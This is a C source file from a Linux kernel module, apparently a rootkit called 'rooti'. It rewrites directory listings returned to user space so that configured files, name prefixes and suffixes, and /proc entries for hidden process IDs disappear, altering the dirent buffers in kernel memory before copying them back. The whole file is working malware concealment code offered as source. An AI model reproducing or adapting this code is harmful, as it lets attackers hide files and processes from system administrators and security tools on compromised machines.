#include <linux/types.h>
#include <linux/dirent.h>
#include <linux/string.h>
#include <linux/pid.h>
#include "proc.h"
#include "dentry.h"
#include "../../utils.h"
#include "../../config.h"

static bool rooti_should_hide_file_by_name(struct linux_dirent64 *record)
{
    for (int i = 0; i < rooti_config.hidden_files_len; i++) {
        if (strncmp(record->d_name, rooti_config.hidden_files[i], NAME_MAX) == 0) {
            return true;
        }
    }
    return false;
}

static bool rooti_should_hide_file_by_prefix(struct linux_dirent64 *record)
{
    size_t filename_len = strlen(record->d_name);
    size_t prefix_len = 0;

    for (int i = 0; i < rooti_config.hidden_files_prefixes_len; i++) {
        prefix_len = strlen(rooti_config.hidden_files_prefixes[i]);
        if (filename_len >= prefix_len &&
            memcmp(record->d_name, rooti_config.hidden_files_prefixes[i], prefix_len) == 0) {
            return true;
        }
    }
    return false;
}

static bool rooti_should_hide_file_by_suffix(struct linux_dirent64 *record)
{
    size_t filename_len = strlen(record->d_name);
    size_t suffix_len = 0;

    for (int i = 0; i < rooti_config.hidden_files_suffixes_len; i++) {
        suffix_len = strlen(rooti_config.hidden_files_suffixes[i]);
        if (filename_len >= suffix_len &&
            memcmp(record->d_name + filename_len - suffix_len,
                rooti_config.hidden_files_suffixes[i], suffix_len) == 0) {
            return true;
        }
    }
    return false;
}

static bool rooti_should_hide_file(struct linux_dirent64 *record)
{
    if (rooti_should_hide_file_by_name(record))
        return true;
    if (rooti_should_hide_file_by_prefix(record))
        return true;
    if (rooti_should_hide_file_by_suffix(record))
        return true;
    return false;
}

static bool rooti_should_hide_proc(struct linux_dirent64 *record)
{
    pid_t pid;
    int err;

    err = kstrtoint(record->d_name, 0, &pid);
    if (err)
        return false;

    return rooti_proc_is_hidden(pid);
}

static size_t rooti_filter_dir_entry(struct linux_dirent64 *curr_record,
                                     struct linux_dirent64 *prev_record, size_t count)
{
    if (prev_record == NULL) {
        // Shift the entire buffer to override the first record
        count -= curr_record->d_reclen;
        memmove(curr_record, (void *)curr_record + curr_record->d_reclen, count);
    } else {
        // Makes the reader skip over this record
        prev_record->d_reclen += curr_record->d_reclen;
    }
    return count;
}

static size_t rooti_filter_dir_entries(struct linux_dirent64 *records_buf, size_t count,
                                       bool is_proc_dir)
{
    struct linux_dirent64 *curr_record = NULL;
    struct linux_dirent64 *prev_record = NULL;
    unsigned long offset = 0;

    while (offset < count) {
        curr_record = (void *)records_buf + offset;
        if (rooti_should_hide_file(curr_record) || (is_proc_dir && rooti_should_hide_proc(curr_record))) {
            count = rooti_filter_dir_entry(curr_record, prev_record, count);
            if (curr_record == records_buf) {
                continue;
            }
        } else {
            prev_record = curr_record;
        }
        offset += curr_record->d_reclen;
    }
    return count;
}

size_t rooti_hide_dir_entries(struct linux_dirent64 *user_buf, size_t count, bool is_proc_dir)
{
    struct linux_dirent64 *kernel_buf = kmalloc(count, GFP_KERNEL);
    int ret;

    if (kernel_buf == NULL) {
        ROOTI_DEBUG("failed to allocate memory");
        return count;
    }

    ret = copy_from_user(kernel_buf, user_buf, count);
    if (ret > 0) {
        ROOTI_DEBUG("copy_from_user() failed: %d", ret);
        goto out;
    }

    count = rooti_filter_dir_entries(kernel_buf, count, is_proc_dir);

    ret = copy_to_user(user_buf, kernel_buf, count);
    if (ret > 0) {
        ROOTI_DEBUG("copy_to_user() failed: %d", ret);
        goto out;
    }

out:
    kfree(kernel_buf);
    return count;
}
